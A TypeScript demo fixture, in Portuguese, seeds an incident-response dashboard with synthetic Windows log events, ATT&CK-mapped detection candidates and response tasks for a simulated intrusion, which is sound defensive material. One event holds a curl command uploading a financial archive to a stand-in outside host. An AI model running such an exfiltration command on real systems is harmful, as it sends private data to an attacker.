import type { AuditEntry, Deliverable, DetectionCandidate, EvidenceItem, ResponseItem, TimelineEvent } from "../types";

const stamp = (minute: number, second: number) => `2026-11-18T${String(10 + Math.floor(minute / 60)).padStart(2, "0")}:${String(minute % 60).padStart(2, "0")}:${String(second).padStart(2, "0")}Z`;

function event(input: Partial<TimelineEvent> & Pick<TimelineEvent, "id" | "recordId" | "timestamp" | "eventId" | "summary">): TimelineEvent {
  return {
    rawReference: `record:${input.recordId}`,
    channel: "Security",
    provider: "Microsoft-Windows-Security-Auditing",
    sourceType: "EVTX",
    host: "WS-024",
    account: "ana.exemplo",
    severity: "INFO",
    action: "observed",
    outcome: "observed",
    evidenceId: "ev-demo-001",
    parser: "evtx 0.9 / lume-normalizer DEMO",
    normalizationStatus: "NORMALIZED",
    candidateIds: [],
    fields: {},
    ...input,
  };
}

const failures = Array.from({ length: 10 }, (_, index) => event({
  id: `evt-${410 + index}`,
  recordId: 410 + index,
  timestamp: new Date(Date.UTC(2026, 10, 18, 10, 31, index * 31)).toISOString(),
  eventId: 4625,
  action: "logon_failed",
  outcome: "failure",
  severity: index === 9 ? "MEDIUM" : "INFO",
  sourceIp: "198.51.100.24",
  summary: "Falha de logon pela rede",
  candidateIds: ["cand-auth-001"],
  fields: { LogonType: 3, Status: "0xC000006D", WorkstationName: "EXT-DEMO" },
}));

const remaining: TimelineEvent[] = [
  event({ id: "evt-420", recordId: 420, timestamp: stamp(36, 17), eventId: 4624, action: "logon", outcome: "success", severity: "HIGH", sourceIp: "198.51.100.24", summary: "Logon bem-sucedido após rajada de falhas", candidateIds: ["cand-auth-002"], fields: { LogonType: 3, AuthenticationPackageName: "NTLM" } }),
  event({ id: "evt-421", recordId: 421, timestamp: stamp(38, 49), eventId: 4104, channel: "PowerShell", provider: "Microsoft-Windows-PowerShell", action: "script_block", severity: "MEDIUM", process: "powershell.exe", commandLine: "powershell -enc [CONTEÚDO DEMO OMITIDO]", summary: "PowerShell com comando codificado", candidateIds: ["cand-exec-001"], fields: { ScriptBlockId: "demo-script-001", Payload: "[OMITIDO NO MOCKUP]" } }),
  event({ id: "evt-422", recordId: 422, timestamp: stamp(40, 11), eventId: 4720, action: "user_created", severity: "MEDIUM", account: "svc.sync.demo", summary: "Conta de usuário criada", candidateIds: ["cand-pers-001"], fields: { TargetUserName: "svc.sync.demo" } }),
  event({ id: "evt-423", recordId: 423, timestamp: stamp(41, 2), eventId: 4732, action: "group_changed", severity: "HIGH", account: "svc.sync.demo", summary: "Conta adicionada a Administrators", candidateIds: ["cand-priv-002"], fields: { TargetUserName: "svc.sync.demo", GroupName: "Administrators" } }),
  event({ id: "evt-424", recordId: 424, timestamp: stamp(44, 10), eventId: 4624, action: "logon", outcome: "success", severity: "MEDIUM", sourceIp: "192.168.10.24", destinationIp: "192.168.10.10", host: "SRV-AD-01", summary: "Logon RDP de máquina interna", candidateIds: ["cand-lateral-001"], fields: { LogonType: 10 } }),
  event({ id: "evt-425", recordId: 425, timestamp: stamp(46, 21), eventId: 4688, action: "process_created", severity: "LOW", process: "7z.exe", commandLine: "7z a demo-financeiro.zip ./dados-demo", summary: "Compactação de arquivos por linha de comando", candidateIds: ["cand-coll-001"], fields: { CommandLine: "7z a demo-financeiro.zip ./dados-demo" } }),
  event({ id: "evt-426", recordId: 426, timestamp: stamp(48, 3), eventId: 4688, action: "process_created", severity: "MEDIUM", process: "curl.exe", commandLine: "curl --upload-file demo-financeiro.zip https://upload.example/demo", summary: "Tentativa de envio com curl", candidateIds: ["cand-exfil-001"], fields: { CommandLine: "curl --upload-file [DEMO]" } }),
  event({ id: "evt-427", recordId: 427, timestamp: stamp(50, 44), eventId: 1102, action: "log_cleared", severity: "HIGH", summary: "Log Security apagado", candidateIds: ["cand-evas-001"], fields: { Channel: "Security" } }),
  event({ id: "evt-428", recordId: 428, timestamp: stamp(52, 15), eventId: 9999, channel: "JSONL", provider: "lume-jsonl-demo", sourceType: "JSONL", evidenceId: "ev-demo-002", parser: "jsonl bounded reader DEMO", action: "mailbox_rule_created", severity: "LOW", summary: "Regra de encaminhamento criada no mailbox DEMO", fields: { RuleName: "archive-external-demo", Destination: "archive@example" } }),
];

export const timelineEvents: TimelineEvent[] = [...failures, ...remaining];
const firstDemoEvent = timelineEvents[0];
const lastDemoCandidateEvent = timelineEvents.at(-2);
if (!firstDemoEvent || !lastDemoCandidateEvent) throw new Error("A timeline DEMO exige eventos suficientes para os candidatos");

export const evidenceItems: EvidenceItem[] = [
  { id: "ev-demo-001", originalFilename: "DEMO_security.evtx", format: "EVTX", sizeBytes: 2_166_784, sha256: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", importedAt: stamp(30, 0), status: "DEMO", custody: "VERIFIED", source: "Workstation DEMO", providedBy: "Operador DEMO", collectionMethod: "Fixture sintética, sem custódia real", eventCount: timelineEvents.filter((item) => item.evidenceId === "ev-demo-001").length, warningCount: 1 },
  { id: "ev-demo-002", originalFilename: "DEMO_mailbox.jsonl", format: "JSONL", sizeBytes: 86_016, sha256: "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb", importedAt: stamp(30, 22), status: "DEMO", custody: "VERIFIED", source: "Mailbox DEMO", providedBy: "Operador DEMO", collectionMethod: "Fixture sintética, sem custódia real", eventCount: timelineEvents.filter((item) => item.evidenceId === "ev-demo-002").length, warningCount: 0 },
];

const candidate = (input: Pick<DetectionCandidate, "id" | "ruleId" | "title" | "severity" | "confidence" | "tactic" | "techniqueId" | "eventRefs" | "limitations"> & Partial<DetectionCandidate>): DetectionCandidate => ({
  ruleVersion: "1", ruleSetVersion: "2026.11.1", description: input.title, status: "PENDING", evidenceId: "ev-demo-001", firstSeen: firstDemoEvent.timestamp, lastSeen: lastDemoCandidateEvent.timestamp, host: "WS-024", user: "ana.exemplo", ...input,
});

export const detectionCandidates: DetectionCandidate[] = [
  candidate({ id: "cand-auth-001", ruleId: "R-AUTH-001", title: "Rajada de falhas de logon", severity: "MEDIUM", confidence: "LOW", tactic: "CREDENTIAL_ACCESS", techniqueId: "T1110", eventRefs: failures.map((item) => item.rawReference), sourceIp: "198.51.100.24", limitations: "Pode ser serviço com senha vencida ou erro operacional; não distingue ataque de erro." }),
  candidate({ id: "cand-auth-002", ruleId: "R-AUTH-002", title: "Logon bem-sucedido depois de rajada", severity: "HIGH", confidence: "MEDIUM", tactic: "INITIAL_ACCESS", techniqueId: "T1078", eventRefs: [...failures.map((item) => item.rawReference), "record:420"], sourceIp: "198.51.100.24", limitations: "Indica possível sucesso de adivinhação, não prova que o logon foi do atacante." }),
  candidate({ id: "cand-exec-001", ruleId: "R-EXEC-001", title: "PowerShell com comando codificado", severity: "MEDIUM", confidence: "LOW", tactic: "EXECUTION", techniqueId: "T1059.001", eventRefs: ["record:421"], limitations: "Scripts administrativos também usam Base64; o conteúdo precisa de revisão." }),
  candidate({ id: "cand-pers-001", ruleId: "R-PERS-001", title: "Conta de usuário criada", severity: "MEDIUM", confidence: "LOW", tactic: "PERSISTENCE", techniqueId: "T1136", eventRefs: ["record:422"], user: "svc.sync.demo", limitations: "Criação de contas pode ser legítima; correlacione com logon e grupo privilegiado." }),
  candidate({ id: "cand-priv-002", ruleId: "R-PRIV-002", title: "Conta adicionada a grupo privilegiado", severity: "HIGH", confidence: "LOW", tactic: "PRIVILEGE_ESCALATION", techniqueId: "T1098", eventRefs: ["record:423"], user: "svc.sync.demo", limitations: "A regra não sabe se houve chamado ou aprovação administrativa." }),
  candidate({ id: "cand-lateral-001", ruleId: "R-LATERAL-001", title: "RDP a partir de máquina interna", severity: "MEDIUM", confidence: "LOW", tactic: "LATERAL_MOVEMENT", techniqueId: "T1021.001", eventRefs: ["record:424"], sourceIp: "192.168.10.24", limitations: "Administração remota legítima tem o mesmo aspecto no log." }),
  candidate({ id: "cand-coll-001", ruleId: "R-COLL-001", title: "Compactação de dados", severity: "LOW", confidence: "LOW", tactic: "COLLECTION", techniqueId: "T1560.001", eventRefs: ["record:425"], limitations: "Compactar arquivos é rotina; só ganha peso com outros sinais." }),
  candidate({ id: "cand-exfil-001", ruleId: "R-EXFIL-001", title: "Ferramenta de envio por linha de comando", severity: "MEDIUM", confidence: "LOW", tactic: "EXFILTRATION", techniqueId: "T1567", eventRefs: ["record:426"], limitations: "Não mostra volume nem confirma transferência; sem rede, é uma tentativa observada." }),
  candidate({ id: "cand-evas-001", ruleId: "R-EVAS-001", title: "Log de eventos apagado", severity: "HIGH", confidence: "MEDIUM", tactic: "DEFENSE_EVASION", techniqueId: "T1070.001", eventRefs: ["record:427"], limitations: "Limpeza pode ser manutenção; exige conferir quem limpou e por quê." }),
];

export const responseItems: ResponseItem[] = [
  { id: "plan-001", domain: "Identidade", action: "Revogar sessões e redefinir a credencial DEMO", priority: "P1", state: "IN_PROGRESS", owner: "Analista DEMO", verification: "Confirmar revogação na fonte de identidade e registrar evidência." },
  { id: "plan-002", domain: "Containment", action: "Isolar WS-024 da rede de produção DEMO", priority: "P1", state: "NOT_VERIFIED", owner: "Não atribuído", verification: "Validar isolamento sem apagar os artefatos de origem." },
  { id: "plan-003", domain: "Email", action: "Revisar regras de encaminhamento do mailbox DEMO", priority: "P2", state: "NOT_VERIFIED", owner: "Não atribuído", verification: "Comparar regras antes/depois e preservar exportação." },
  { id: "plan-004", domain: "Telemetry", action: "Cobrir lacuna de Sysmon no período DEMO", priority: "P2", state: "NOT_VERIFIED", owner: "Não atribuído", verification: "Declarar período não medido; não interpretar como ausência de ataque." },
];

export const deliverables: Deliverable[] = [
  { id: "doc-1", title: "Entregável 1: Análise de impacto", format: "DOCX", status: "READY", sizeBytes: 48_128, sha256: "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc" },
  { id: "doc-2", title: "Entregável 2: Análise de riscos", format: "PDF", status: "READY", sizeBytes: 92_304, sha256: "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd" },
  { id: "doc-3", title: "Entregável 3: Perfil NIST CSF", format: "DOCX", status: "OUTDATED", sizeBytes: 51_200, sha256: "eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee" },
  { id: "doc-4", title: "Eventos filtrados DEMO", format: "JSON", status: "READY", sizeBytes: 18_402, sha256: "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff" },
];

export const auditEntries: AuditEntry[] = [
  { id: "audit-001", timestamp: stamp(30, 0), action: "EVIDENCE_IMPORTED", actor: "operador-demo", state: "DEMO", hash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" },
  { id: "audit-002", timestamp: stamp(36, 18), action: "CANDIDATE_CREATED", actor: "engine-demo", state: "DEMO", hash: "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb" },
  { id: "audit-003", timestamp: stamp(45, 0), action: "EVENT_BOOKMARKED", actor: "operador-demo", state: "DEMO", hash: "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc" },
  { id: "audit-004", timestamp: stamp(52, 20), action: "DEMO_DATASET_SEEDED", actor: "lume-demo", state: "DEMO", hash: "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd" },
];
